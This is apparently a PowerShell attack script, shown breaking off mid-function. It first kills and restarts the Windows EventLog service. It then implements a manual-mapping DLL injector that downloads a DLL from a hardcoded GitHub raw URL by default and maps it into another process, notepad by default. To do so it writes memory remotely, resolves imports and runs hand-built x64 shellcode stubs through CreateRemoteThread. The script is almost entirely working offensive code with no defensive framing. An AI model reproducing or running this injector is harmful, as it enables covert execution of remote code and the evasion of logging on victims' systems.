$svc = Get-CimInstance Win32_Service -Filter "Name='EventLog'"
if ($null -eq $svc -or $svc.ProcessId -le 0) {
    return
}

$targetPid = $svc.ProcessId
try {
    Stop-Process -Id $targetPid -Force -ErrorAction Stop
}
catch {
}

Start-Sleep -Seconds 3
try {
    Start-Service -Name EventLog -ErrorAction Stop
}
catch {
}

Get-CimInstance Win32_Service -Filter "Name='EventLog'" | Select-Object Name, State, Status, ProcessId
param(
    [string]$TargetName = "notepad",
    [string]$DllUrl = "https://raw.githubusercontent.com/EIEI12344/Flex/refs/heads/main/asd.dll",
    [string]$LocalDllPath = "",
    [switch]$SkipTlsCallbacks,
    [switch]$SkipFunctionTable,
    [switch]$VerbosePeReport
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

Add-Type @"
using System;
using System.Runtime.InteropServices;

public class PersistentManualMapperWin32 {
    [Flags]
    public enum ProcessAccess : uint {
        VMOperation = 0x0008,
        VMRead = 0x0010,
        VMWrite = 0x0020,
        CreateThread = 0x0002,
        QueryInformation = 0x0400,
        AllStandard = VMOperation | VMRead | VMWrite | CreateThread | QueryInformation
    }

    public const uint MEM_COMMIT = 0x1000;
    public const uint MEM_RESERVE = 0x2000;
    public const uint MEM_RELEASE = 0x8000;

    public const uint PAGE_NOACCESS = 0x01;
    public const uint PAGE_READONLY = 0x02;
    public const uint PAGE_READWRITE = 0x04;
    public const uint PAGE_EXECUTE = 0x10;
    public const uint PAGE_EXECUTE_READ = 0x20;
    public const uint PAGE_EXECUTE_READWRITE = 0x40;

    public const uint INFINITE = 0xFFFFFFFF;
    public const uint WAIT_OBJECT_0 = 0x00000000;

    public const uint IMAGE_SCN_MEM_EXECUTE = 0x20000000;
    public const uint IMAGE_SCN_MEM_READ    = 0x40000000;
    public const uint IMAGE_SCN_MEM_WRITE   = 0x80000000;

    public const ushort IMAGE_FILE_MACHINE_AMD64 = 0x8664;
    public const ushort IMAGE_NT_OPTIONAL_HDR64_MAGIC = 0x020B;
    public const uint IMAGE_DOS_SIGNATURE = 0x5A4D;
    public const uint IMAGE_NT_SIGNATURE = 0x00004550;

    public const int IMAGE_DIRECTORY_ENTRY_EXPORT    = 0;
    public const int IMAGE_DIRECTORY_ENTRY_IMPORT    = 1;
    public const int IMAGE_DIRECTORY_ENTRY_RESOURCE  = 2;
    public const int IMAGE_DIRECTORY_ENTRY_EXCEPTION = 3;
    public const int IMAGE_DIRECTORY_ENTRY_BASERELOC = 5;
    public const int IMAGE_DIRECTORY_ENTRY_TLS       = 9;

    public const int IMAGE_REL_BASED_ABSOLUTE = 0;
    public const int IMAGE_REL_BASED_DIR64    = 10;

    public const uint DLL_PROCESS_ATTACH = 1;

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(ProcessAccess desiredAccess, bool inheritHandle, int processId);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualFreeEx(IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize, uint dwFreeType);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool VirtualProtectEx(IntPtr hProcess, IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, UIntPtr nSize, out UIntPtr lpNumberOfBytesRead);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, UIntPtr nSize, out UIntPtr lpNumberOfBytesWritten);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern uint WaitForSingleObject(IntPtr hHandle, uint dwMilliseconds);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool GetExitCodeThread(IntPtr hThread, out uint lpExitCode);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
    public static extern IntPtr GetModuleHandleA(string lpModuleName);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, IntPtr lpProcName);

    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Ansi)]
    public static extern IntPtr LoadLibraryA(string lpLibFileName);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);
}
"@

function Read-U16 {
    param([byte[]]$Buffer, [int]$Offset)
    if ($Offset -lt 0 -or ($Offset + 2) -gt $Buffer.Length) {
        throw "Read-U16 out of range at offset $Offset (buffer length $($Buffer.Length))"
    }
    return [BitConverter]::ToUInt16($Buffer, $Offset)
}

function Read-U32 {
    param([byte[]]$Buffer, [int]$Offset)
    if ($Offset -lt 0 -or ($Offset + 4) -gt $Buffer.Length) {
        throw "Read-U32 out of range at offset $Offset (buffer length $($Buffer.Length))"
    }
    return [BitConverter]::ToUInt32($Buffer, $Offset)
}

function Read-I32 {
    param([byte[]]$Buffer, [int]$Offset)
    if ($Offset -lt 0 -or ($Offset + 4) -gt $Buffer.Length) {
        throw "Read-I32 out of range at offset $Offset (buffer length $($Buffer.Length))"
    }
    return [BitConverter]::ToInt32($Buffer, $Offset)
}

function Read-U64 {
    param([byte[]]$Buffer, [int]$Offset)
    if ($Offset -lt 0 -or ($Offset + 8) -gt $Buffer.Length) {
        throw "Read-U64 out of range at offset $Offset (buffer length $($Buffer.Length))"
    }
    return [BitConverter]::ToUInt64($Buffer, $Offset)
}

function Write-U64 {
    param([byte[]]$Buffer, [int]$Offset, [uint64]$Value)
    if ($Offset -lt 0 -or ($Offset + 8) -gt $Buffer.Length) {
        throw "Write-U64 out of range at offset $Offset (buffer length $($Buffer.Length))"
    }
    $bytes = [BitConverter]::GetBytes($Value)
    [Array]::Copy($bytes, 0, $Buffer, $Offset, 8)
}

function Read-CString {
    param([byte[]]$Buffer, [int]$Offset, [int]$MaxLength = 4096)
    if ($Offset -lt 0 -or $Offset -ge $Buffer.Length) { return "" }
    $list = New-Object System.Collections.Generic.List[byte]
    $i = $Offset
    $count = 0
    while ($i -lt $Buffer.Length -and $count -lt $MaxLength -and $Buffer[$i] -ne 0) {
        $list.Add($Buffer[$i])
        $i++
        $count++
    }
    return [System.Text.Encoding]::ASCII.GetString($list.ToArray())
}

function Read-SectionName {
    param([byte[]]$Buffer, [int]$SectionHeaderOffset)
    $list = New-Object System.Collections.Generic.List[byte]
    for ($i = 0; $i -lt 8; $i++) {
        $b = $Buffer[$SectionHeaderOffset + $i]
        if ($b -eq 0) { break }
        $list.Add($b)
    }
    return [System.Text.Encoding]::ASCII.GetString($list.ToArray())
}

function Get-DllBytesFromSource {
    param(
        [string]$LocalPath,
        [string]$Url
    )

    if (-not [string]::IsNullOrWhiteSpace($LocalPath)) {
        if (-not (Test-Path -LiteralPath $LocalPath)) {
            throw "LocalDllPath not found: $LocalPath"
        }
        $resolved = (Resolve-Path -LiteralPath $LocalPath).Path
        Write-Host "Loading PE bytes from local file: $resolved"
        [byte[]]$bytes = [System.IO.File]::ReadAllBytes($resolved)
        if (-not $bytes -or $bytes.Length -lt 64) {
            throw "Local PE file is empty or too small"
        }
        return $bytes
    }

    if ([string]::IsNullOrWhiteSpace($Url)) {
        throw "Either LocalDllPath or DllUrl must be provided"
    }

    $wc = New-Object System.Net.WebClient
    try {
        [byte[]]$bytes = $wc.DownloadData($Url)
    } finally {
        $wc.Dispose()
    }

    if (-not $bytes -or $bytes.Length -lt 64) {
        throw "Downloaded PE buffer is empty or too small"
    }
    return $bytes
}

function Get-DataDirectoryEntry {
    param(
        [byte[]]$Buffer,
        [int]$DataDirStartOffset,
        [int]$Index
    )
    $entryOffset = $DataDirStartOffset + ($Index * 8)
    $rva = Read-U32 -Buffer $Buffer -Offset $entryOffset
    $size = Read-U32 -Buffer $Buffer -Offset ($entryOffset + 4)
    return [PSCustomObject]@{
        Index = $Index
        Rva   = $rva
        Size  = $size
    }
}

function Parse-Pe32Plus {
    param([byte[]]$Buffer)

    if (-not $Buffer -or $Buffer.Length -lt 64) {
        throw "Buffer too small for DOS header"
    }

    $eMagic = Read-U16 -Buffer $Buffer -Offset 0
    if ($eMagic -ne [PersistentManualMapperWin32]::IMAGE_DOS_SIGNATURE) {
        throw ("Invalid DOS magic: 0x{0:X4}" -f $eMagic)
    }

    $eLfanew = Read-I32 -Buffer $Buffer -Offset 0x3C
    if ($eLfanew -lt 0 -or ($eLfanew + 24) -gt $Buffer.Length) {
        throw "Invalid e_lfanew: $eLfanew"
    }

    $ntSig = Read-U32 -Buffer $Buffer -Offset $eLfanew
    if ($ntSig -ne [PersistentManualMapperWin32]::IMAGE_NT_SIGNATURE) {
        throw ("Invalid NT signature: 0x{0:X8}" -f $ntSig)
    }

    $fileHeaderOff = $eLfanew + 4
    $machine = Read-U16 -Buffer $Buffer -Offset $fileHeaderOff
    $numSections = Read-U16 -Buffer $Buffer -Offset ($fileHeaderOff + 2)
    $timeDateStamp = Read-U32 -Buffer $Buffer -Offset ($fileHeaderOff + 4)
    $sizeOfOptionalHeader = Read-U16 -Buffer $Buffer -Offset ($fileHeaderOff + 16)
    $characteristics = Read-U16 -Buffer $Buffer -Offset ($fileHeaderOff + 18)

    if ($machine -ne [PersistentManualMapperWin32]::IMAGE_FILE_MACHINE_AMD64) {
        throw ("Unsupported machine architecture: 0x{0:X4} (expected x64 0x8664)" -f $machine)
    }

    $optOff = $fileHeaderOff + 20
    if (($optOff + 2) -gt $Buffer.Length) {
        throw "Optional header truncated"
    }

    $optMagic = Read-U16 -Buffer $Buffer -Offset $optOff
    if ($optMagic -ne [PersistentManualMapperWin32]::IMAGE_NT_OPTIONAL_HDR64_MAGIC) {
        throw ("Expected PE32+ optional header magic 0x020B, got 0x{0:X4}" -f $optMagic)
    }

    $entryPointRva = Read-U32 -Buffer $Buffer -Offset ($optOff + 16)
    $imageBasePref = Read-U64 -Buffer $Buffer -Offset ($optOff + 24)
    $sectionAlignment = Read-U32 -Buffer $Buffer -Offset ($optOff + 32)
    $fileAlignment = Read-U32 -Buffer $Buffer -Offset ($optOff + 36)
    $sizeOfImage = Read-U32 -Buffer $Buffer -Offset ($optOff + 56)
    $sizeOfHeaders = Read-U32 -Buffer $Buffer -Offset ($optOff + 60)
    $subsystem = Read-U16 -Buffer $Buffer -Offset ($optOff + 68)
    $dllCharacteristics = Read-U16 -Buffer $Buffer -Offset ($optOff + 70)
    $numberOfRvaAndSizes = Read-U32 -Buffer $Buffer -Offset ($optOff + 108)

    if ($sizeOfImage -eq 0 -or $sizeOfImage -gt 0x40000000) {
        throw ("Implausible SizeOfImage: 0x{0:X8}" -f $sizeOfImage)
    }

    $dataDirOff = $optOff + 112
    $exportDir    = if ($numberOfRvaAndSizes -gt 0) { Get-DataDirectoryEntry -Buffer $Buffer -DataDirStartOffset $dataDirOff -Index 0 } else { $null }
    $importDir    = if ($numberOfRvaAndSizes -gt 1) { Get-DataDirectoryEntry -Buffer $Buffer -DataDirStartOffset $dataDirOff -Index 1 } else { $null }
    $resourceDir  = if ($numberOfRvaAndSizes -gt 2) { Get-DataDirectoryEntry -Buffer $Buffer -DataDirStartOffset $dataDirOff -Index 2 } else { $null }
    $exceptionDir = if ($numberOfRvaAndSizes -gt 3) { Get-DataDirectoryEntry -Buffer $Buffer -DataDirStartOffset $dataDirOff -Index 3 } else { $null }
    $relocDir     = if ($numberOfRvaAndSizes -gt 5) { Get-DataDirectoryEntry -Buffer $Buffer -DataDirStartOffset $dataDirOff -Index 5 } else { $null }
    $tlsDir       = if ($numberOfRvaAndSizes -gt 9) { Get-DataDirectoryEntry -Buffer $Buffer -DataDirStartOffset $dataDirOff -Index 9 } else { $null }

    $sectionTableOff = $optOff + $sizeOfOptionalHeader
    if (($sectionTableOff + ($numSections * 40)) -gt $Buffer.Length) {
        throw "Section table extends past PE file buffer"
    }

    $sections = New-Object System.Collections.Generic.List[object]
    for ($s = 0; $s -lt $numSections; $s++) {
        $shOff = $sectionTableOff + ($s * 40)
        $secName = Read-SectionName -Buffer $Buffer -SectionHeaderOffset $shOff
        $vSize = Read-U32 -Buffer $Buffer -Offset ($shOff + 8)
        $vAddr = Read-U32 -Buffer $Buffer -Offset ($shOff + 12)
        $rawSize = Read-U32 -Buffer $Buffer -Offset ($shOff + 16)
        $rawPtr = Read-U32 -Buffer $Buffer -Offset ($shOff + 20)
        $secChars = Read-U32 -Buffer $Buffer -Offset ($shOff + 36)

        $sections.Add([PSCustomObject]@{
            Index            = $s
            Name             = $secName
            VirtualSize      = $vSize
            VirtualAddress   = $vAddr
            SizeOfRawData    = $rawSize
            PointerToRawData = $rawPtr
            Characteristics  = $secChars
        })
    }

    return [PSCustomObject]@{
        Machine            = $machine
        NumSections        = $numSections
        TimeDateStamp      = $timeDateStamp
        Characteristics    = $characteristics
        EntryPointRva      = $entryPointRva
        ImageBasePref      = $imageBasePref
        SectionAlignment   = $sectionAlignment
        FileAlignment      = $fileAlignment
        SizeOfImage        = $sizeOfImage
        SizeOfHeaders      = $sizeOfHeaders
        Subsystem          = $subsystem
        DllCharacteristics = $dllCharacteristics
        NumberOfRvaAndSizes = $numberOfRvaAndSizes
        ExportDir          = $exportDir
        ImportDir          = $importDir
        ResourceDir        = $resourceDir
        ExceptionDir       = $exceptionDir
        RelocDir           = $relocDir
        TlsDir             = $tlsDir
        Sections           = $sections
    }
}

function Write-PeSummary {
    param($PeInfo, [switch]$Detailed)


    if ($PeInfo.ExportDir)    { }
    if ($PeInfo.ImportDir)    { }
    if ($PeInfo.ResourceDir)  { }
    if ($PeInfo.ExceptionDir) { }
    if ($PeInfo.RelocDir)     { }
    if ($PeInfo.TlsDir)       { }

    foreach ($sec in $PeInfo.Sections) {
    if ($Detailed -or $sec.Name -in @(".text", ".rdata", ".data", ".pdata", ".reloc", ".tls")) {
    }
    }
}

function Build-MappedImageBuffer {
    param(
        [byte[]]$RawPeBytes,
        $PeInfo
    )

    [byte[]]$mapped = New-Object byte[] ([int]$PeInfo.SizeOfImage)

    $headerCopyLen = [Math]::Min([int]$PeInfo.SizeOfHeaders, $RawPeBytes.Length)
    $headerCopyLen = [Math]::Min($headerCopyLen, $mapped.Length)
    if ($headerCopyLen -gt 0) {
        [Array]::Copy($RawPeBytes, 0, $mapped, 0, $headerCopyLen)
    }

    foreach ($sec in $PeInfo.Sections) {
        $vAddr = [int]$sec.VirtualAddress
        $vSize = [int]$sec.VirtualSize
        $rawPtr = [int]$sec.PointerToRawData
        $rawSize = [int]$sec.SizeOfRawData

        if ($vAddr -lt 0 -or $vAddr -ge $mapped.Length) {
            Write-Host ("Warning: section {0} VirtualAddress 0x{1:X8} outside mapped image" -f $sec.Name, $sec.VirtualAddress)
            continue
        }

        $maxSpan = $mapped.Length - $vAddr
        $targetSpan = if ($vSize -gt 0) { [Math]::Min($vSize, $maxSpan) } else { [Math]::Min($rawSize, $maxSpan) }
        $copyLen = [Math]::Min($rawSize, $targetSpan)

        if ($copyLen -gt 0 -and $rawPtr -ge 0 -and ($rawPtr + $copyLen) -le $RawPeBytes.Length) {
            [Array]::Copy($RawPeBytes, $rawPtr, $mapped, $vAddr, $copyLen)
        }
    }

    return $mapped
}

function Apply-BaseRelocations {
    param(
        [byte[]]$MappedImage,
        $PeInfo,
        [int64]$Delta
    )

    if ($Delta -eq 0) {
        return
    }

    if (-not $PeInfo.RelocDir -or $PeInfo.RelocDir.Rva -eq 0 -or $PeInfo.RelocDir.Size -eq 0) {
        return
    }

    $cur = [int]$PeInfo.RelocDir.Rva
    $end = [int]([Math]::Min([uint64]($PeInfo.RelocDir.Rva + $PeInfo.RelocDir.Size), [uint64]$MappedImage.Length))
    $dir64Count = 0
    $absCount = 0
    $otherTypes = @{}

    while (($cur + 8) -le $end) {
        $pageRva = Read-U32 -Buffer $MappedImage -Offset $cur
        $blockSize = Read-U32 -Buffer $MappedImage -Offset ($cur + 4)

        if ($blockSize -lt 8 -or ($cur + $blockSize) -gt $MappedImage.Length) {
            break
        }

        $entryCount = [int](($blockSize - 8) / 2)
        for ($i = 0; $i -lt $entryCount; $i++) {
            $entry = Read-U16 -Buffer $MappedImage -Offset ($cur + 8 + ($i * 2))
            $relType = ($entry -band 0xF000) -shr 12
            $relOff = $entry -band 0x0FFF

            switch ($relType) {
                ([PersistentManualMapperWin32]::IMAGE_REL_BASED_ABSOLUTE) {
                    $absCount++
                }
                ([PersistentManualMapperWin32]::IMAGE_REL_BASED_DIR64) {
                    $patchOff = [int]($pageRva + $relOff)
                    if (($patchOff + 8) -le $MappedImage.Length) {
                        $origVal = Read-U64 -Buffer $MappedImage -Offset $patchOff
                        $newVal = [uint64]([int64]$origVal + $Delta)
                        Write-U64 -Buffer $MappedImage -Offset $patchOff -Value $newVal
                        $dir64Count++
                    }
                }
                default {
                    if (-not $otherTypes.ContainsKey($relType)) {
                        $otherTypes[$relType] = 0
                    }
                    $otherTypes[$relType]++
                }
            }
        }

        $cur += [int]$blockSize
    }
    foreach ($k in $otherTypes.Keys) {
        Write-Host ("  Unhandled relocation type {0}: count={1}" -f $k, $otherTypes[$k])
    }
}

function Invoke-RemoteLoadLibraryA {
    param(
        [IntPtr]$ProcessHandle,
        [string]$ModuleName
    )

    $k32 = [PersistentManualMapperWin32]::GetModuleHandleA("kernel32.dll")
    if ($k32 -eq [IntPtr]::Zero) {
        throw "GetModuleHandleA(kernel32.dll) failed"
    }

    $loadLibAddr = [PersistentManualMapperWin32]::GetProcAddress($k32, "LoadLibraryA")
    if ($loadLibAddr -eq [IntPtr]::Zero) {
        throw "GetProcAddress(LoadLibraryA) failed"
    }

    $nameBytes = [System.Text.Encoding]::ASCII.GetBytes($ModuleName + [char]0)
    $remoteStr = [PersistentManualMapperWin32]::VirtualAllocEx(
        $ProcessHandle,
        [IntPtr]::Zero,
        [UIntPtr][uint64]$nameBytes.Length,
        ([PersistentManualMapperWin32]::MEM_COMMIT -bor [PersistentManualMapperWin32]::MEM_RESERVE),
        [PersistentManualMapperWin32]::PAGE_READWRITE
    )
    if ($remoteStr -eq [IntPtr]::Zero) {
        throw "VirtualAllocEx failed for remote module string: $ModuleName"
    }

    try {
        $written = [UIntPtr]::Zero
        if (-not [PersistentManualMapperWin32]::WriteProcessMemory($ProcessHandle, $remoteStr, $nameBytes, [UIntPtr][uint64]$nameBytes.Length, [ref]$written)) {
            throw "WriteProcessMemory failed for remote module string: $ModuleName"
        }

        $tid = 0
        $hThread = [PersistentManualMapperWin32]::CreateRemoteThread(
            $ProcessHandle,
            [IntPtr]::Zero,
            [UIntPtr]::Zero,
            $loadLibAddr,
            $remoteStr,
            0,
            [ref]$tid
        )
        if ($hThread -eq [IntPtr]::Zero) {
            throw "CreateRemoteThread failed for LoadLibraryA($ModuleName)"
        }

        try {
            $waitRes = [PersistentManualMapperWin32]::WaitForSingleObject($hThread, [PersistentManualMapperWin32]::INFINITE)
            if ($waitRes -ne [PersistentManualMapperWin32]::WAIT_OBJECT_0) {
                throw ("WaitForSingleObject failed for LoadLibraryA({0}): 0x{1:X8}" -f $ModuleName, $waitRes)
            }
            $exitCode = 0
            [PersistentManualMapperWin32]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
            Write-Host ("  Remote LoadLibraryA({0}) thread exit code: 0x{1:X8}" -f $ModuleName, $exitCode)
        } finally {
            [PersistentManualMapperWin32]::CloseHandle($hThread) | Out-Null
        }
    } finally {
        [PersistentManualMapperWin32]::VirtualFreeEx($ProcessHandle, $remoteStr, [UIntPtr]::Zero, [PersistentManualMapperWin32]::MEM_RELEASE) | Out-Null
    }
}

function Resolve-ImportAddressTable {
    param(
        [byte[]]$MappedImage,
        $PeInfo,
        [IntPtr]$ProcessHandle
    )

    if (-not $PeInfo.ImportDir -or $PeInfo.ImportDir.Rva -eq 0) {
        Write-Host "No import directory present."
        return
    }

    $descOff = [int]$PeInfo.ImportDir.Rva
    $moduleCount = 0
    $funcCount = 0

    while (($descOff + 20) -le $MappedImage.Length) {
        $oftRva  = Read-U32 -Buffer $MappedImage -Offset $descOff
        $nameRva = Read-U32 -Buffer $MappedImage -Offset ($descOff + 12)
        $ftRva   = Read-U32 -Buffer $MappedImage -Offset ($descOff + 16)

        if ($oftRva -eq 0 -and $nameRva -eq 0 -and $ftRva -eq 0) {
            break
        }

        $dllName = Read-CString -Buffer $MappedImage -Offset ([int]$nameRva) -MaxLength 260
        if ([string]::IsNullOrWhiteSpace($dllName)) {
            throw ("Empty import DLL name at descriptor offset 0x{0:X}" -f $descOff)
        }

        $moduleCount++

        $hLocalMod = [PersistentManualMapperWin32]::GetModuleHandleA($dllName)
        if ($hLocalMod -eq [IntPtr]::Zero) {
            [PersistentManualMapperWin32]::LoadLibraryA($dllName) | Out-Null
            $hLocalMod = [PersistentManualMapperWin32]::GetModuleHandleA($dllName)
        }
        if ($hLocalMod -eq [IntPtr]::Zero) {
            throw "Failed to load local module '$dllName' for export resolution"
        }

        Invoke-RemoteLoadLibraryA -ProcessHandle $ProcessHandle -ModuleName $dllName

        $lookupRva = if ($oftRva -ne 0) { $oftRva } else { $ftRva }
        $idx = 0
        while ($true) {
            $thunkOff = [int]($lookupRva + ($idx * 8))
            if (($thunkOff + 8) -gt $MappedImage.Length) {
                break
            }

            $thunkVal = Read-U64 -Buffer $MappedImage -Offset $thunkOff
            if ($thunkVal -eq 0) {
                break
            }

            $procAddr = [IntPtr]::Zero
            $isOrdinal = (($thunkVal -band 0x8000000000000000) -ne 0)
            if ($isOrdinal) {
                $ordinal = [uint16]($thunkVal -band 0xFFFF)
                $procAddr = [PersistentManualMapperWin32]::GetProcAddress($hLocalMod, [IntPtr][int64]$ordinal)
                if ($procAddr -eq [IntPtr]::Zero) {
                    throw "GetProcAddress failed for $dllName ordinal #$ordinal"
                }
            } else {
                $hintNameRva = [int]($thunkVal -band 0x7FFFFFFF)
                $funcName = Read-CString -Buffer $MappedImage -Offset ($hintNameRva + 2) -MaxLength 512
                if ([string]::IsNullOrWhiteSpace($funcName)) {
                    throw "Empty import function name at RVA 0x$hintNameRva in $dllName"
                }
                $procAddr = [PersistentManualMapperWin32]::GetProcAddress($hLocalMod, $funcName)
                if ($procAddr -eq [IntPtr]::Zero) {
                    throw "GetProcAddress failed for $dllName!$funcName"
                }
            }

            $iatOff = [int]($ftRva + ($idx * 8))
            Write-U64 -Buffer $MappedImage -Offset $iatOff -Value ([uint64]$procAddr.ToInt64())
            $funcCount++
            $idx++
        }

        $descOff += 20
    }

    Write-Host ("Imports resolved: {0} modules, {1} functions." -f $moduleCount, $funcCount)
}

function Convert-SectionCharacteristicsToProtection {
    param([uint32]$Characteristics)

    $exec  = ($Characteristics -band [PersistentManualMapperWin32]::IMAGE_SCN_MEM_EXECUTE) -ne 0
    $read  = ($Characteristics -band [PersistentManualMapperWin32]::IMAGE_SCN_MEM_READ) -ne 0
    $write = ($Characteristics -band [PersistentManualMapperWin32]::IMAGE_SCN_MEM_WRITE) -ne 0

    if ($exec -and $write) { return [PersistentManualMapperWin32]::PAGE_EXECUTE_READWRITE }
    if ($exec -and $read)  { return [PersistentManualMapperWin32]::PAGE_EXECUTE_READ }
    if ($exec)             { return [PersistentManualMapperWin32]::PAGE_EXECUTE }
    if ($write)            { return [PersistentManualMapperWin32]::PAGE_READWRITE }
    if ($read)             { return [PersistentManualMapperWin32]::PAGE_READONLY }
    return [PersistentManualMapperWin32]::PAGE_NOACCESS
}

function Apply-RemoteSectionProtections {
    param(
        [IntPtr]$ProcessHandle,
        [uint64]$RemoteBaseU64,
        $PeInfo
    )

    foreach ($sec in $PeInfo.Sections) {
        $span = [Math]::Max([int]$sec.VirtualSize, [int]$sec.SizeOfRawData)
        if ($span -le 0) { continue }

        $secAddr = [IntPtr][int64]($RemoteBaseU64 + $sec.VirtualAddress)
        $newProt = Convert-SectionCharacteristicsToProtection -Characteristics $sec.Characteristics
        $oldProt = 0
        $ok = [PersistentManualMapperWin32]::VirtualProtectEx(
            $ProcessHandle,
            $secAddr,
            [UIntPtr][uint64]$span,
            $newProt,
            [ref]$oldProt
        )
    }
}

function Register-RemoteExceptionTable {
    param(
        [IntPtr]$ProcessHandle,
        [uint64]$RemoteBaseU64,
        $PeInfo
    )

    if (-not $PeInfo.ExceptionDir -or $PeInfo.ExceptionDir.Rva -eq 0 -or $PeInfo.ExceptionDir.Size -lt 12) {
        Write-Host "No exception directory (.pdata) to register."
        return
    }

    $entryCount = [uint32]([Math]::Floor([double]$PeInfo.ExceptionDir.Size / 12.0))
    if ($entryCount -eq 0) {
        Write-Host "Exception directory size too small for RUNTIME_FUNCTION entries."
        return
    }

    $k32 = [PersistentManualMapperWin32]::GetModuleHandleA("kernel32.dll")
    $addFuncTableAddr = [PersistentManualMapperWin32]::GetProcAddress($k32, "RtlAddFunctionTable")
    if ($addFuncTableAddr -eq [IntPtr]::Zero) {
        Write-Host "Warning: RtlAddFunctionTable not found in kernel32.dll"
        return
    }

    $funcTableVa = $RemoteBaseU64 + [uint64]$PeInfo.ExceptionDir.Rva

    $stub = New-Object System.Collections.Generic.List[byte]
    $stub.AddRange([byte[]]@(0x55, 0x48, 0x89, 0xE5, 0x48, 0x83, 0xE4, 0xF0, 0x48, 0x83, 0xEC, 0x20))
    $stub.AddRange([byte[]]@(0x48, 0xB9))
    $stub.AddRange([BitConverter]::GetBytes($funcTableVa))
    $stub.AddRange([byte[]]@(0x48, 0xC7, 0xC2))
    $stub.AddRange([BitConverter]::GetBytes([uint32]$entryCount))
    $stub.AddRange([byte[]]@(0x49, 0xB8))
    $stub.AddRange([BitConverter]::GetBytes($RemoteBaseU64))
    $stub.AddRange([byte[]]@(0x48, 0xB8))
    $stub.AddRange([BitConverter]::GetBytes([uint64]$addFuncTableAddr.ToInt64()))
    $stub.AddRange([byte[]]@(0xFF, 0xD0))
    $stub.AddRange([byte[]]@(0x48, 0x89, 0xEC, 0x5D, 0xC3))

    [byte[]]$stubBytes = $stub.ToArray()
    $stubAddr = [PersistentManualMapperWin32]::VirtualAllocEx(
        $ProcessHandle,
        [IntPtr]::Zero,
        [UIntPtr][uint64]$stubBytes.Length,
        ([PersistentManualMapperWin32]::MEM_COMMIT -bor [PersistentManualMapperWin32]::MEM_RESERVE),
        [PersistentManualMapperWin32]::PAGE_EXECUTE_READWRITE
    )
    if ($stubAddr -eq [IntPtr]::Zero) {
        Write-Host "Warning: VirtualAllocEx failed for RtlAddFunctionTable stub"
        return
    }

    try {
        $written = [UIntPtr]::Zero
        if (-not [PersistentManualMapperWin32]::WriteProcessMemory($ProcessHandle, $stubAddr, $stubBytes, [UIntPtr][uint64]$stubBytes.Length, [ref]$written)) {
            Write-Host "Warning: WriteProcessMemory failed for RtlAddFunctionTable stub"
            return
        }

        $tid = 0
        $hThread = [PersistentManualMapperWin32]::CreateRemoteThread(
            $ProcessHandle,
            [IntPtr]::Zero,
            [UIntPtr]::Zero,
            $stubAddr,
            [IntPtr]::Zero,
            0,
            [ref]$tid
        )
        if ($hThread -eq [IntPtr]::Zero) {
            Write-Host "Warning: CreateRemoteThread failed for RtlAddFunctionTable"
            return
        }

        try {
            [PersistentManualMapperWin32]::WaitForSingleObject($hThread, [PersistentManualMapperWin32]::INFINITE) | Out-Null
            $exitCode = 0
            [PersistentManualMapperWin32]::GetExitCodeThread($hThread, [ref]$exitCode) | Out-Null
            Write-Host ("Registered .pdata ({0} entries) via RtlAddFunctionTable -> result={1}" -f $entryCount, $exitCode)
        } finally {
            [PersistentManualMapperWin32]::CloseHandle($hThread) | Out-Null
        }
    } finally {
        [PersistentManualMapperWin32]::VirtualFreeEx($ProcessHandle, $stubAddr, [UIntPtr]::Zero, [PersistentManualMapperWin32]::MEM_RELEASE) | Out-Null
    }
}

function New-X64EntryStub {
    param(
        [uint64]$ModuleBaseVa,
        [uint64]$TargetFunctionVa,
        [uint32]$ReasonForCall
    )

    $stub = New-Object System.Collections.Generic.List[byte]
    $stub.AddRange([byte[]]@(0x55, 0x48, 0x89, 0xE5, 0x48, 0x83, 0xE4, 0xF0, 0x48, 0x83, 0xEC, 0x20))
    $stub.AddRange([byte[]]@(0x48, 0xB9))
    $stub.AddRange([BitConverter]::GetBytes($ModuleBaseVa))
    $stub.AddRange([byte[]]@(0x48, 0xC7, 0xC2))
    $stub.AddRange([BitConverter]::GetBytes($ReasonForCall))
    $stub.AddRange([byte[]]@(0x45, 0x31, 0xC0))
    $stub.AddRange([byte[]]@(0x48, 0xB8))
    $stub.AddRange([BitConverter]::GetBytes($TargetFunctionVa))
    $stub.AddRange([byte[]]@(0xFF, 0xD0))
    $stub.AddRange([byte[]]@(0x48, 0x89, 0xEC, 0x5D, 0xC3))

    return [byte[]]$stub.ToArray()
}

function Invoke-RemoteFunctionStub {
    param(
        [IntPtr]$ProcessHandle,
        [uint64]$ModuleBaseVa,
        [uint64]$TargetFunctionVa,
        [uint32]$ReasonForCall,
        [string]$Label
    )

    [byte[]]$stubBytes = New-X64EntryStub -ModuleBaseVa $ModuleBaseVa -TargetFunctionVa $TargetFunctionVa -ReasonForCall $ReasonForCall
    $stubAddr = [PersistentManualMapperWin32]::VirtualAllocEx(
        $ProcessHandle,
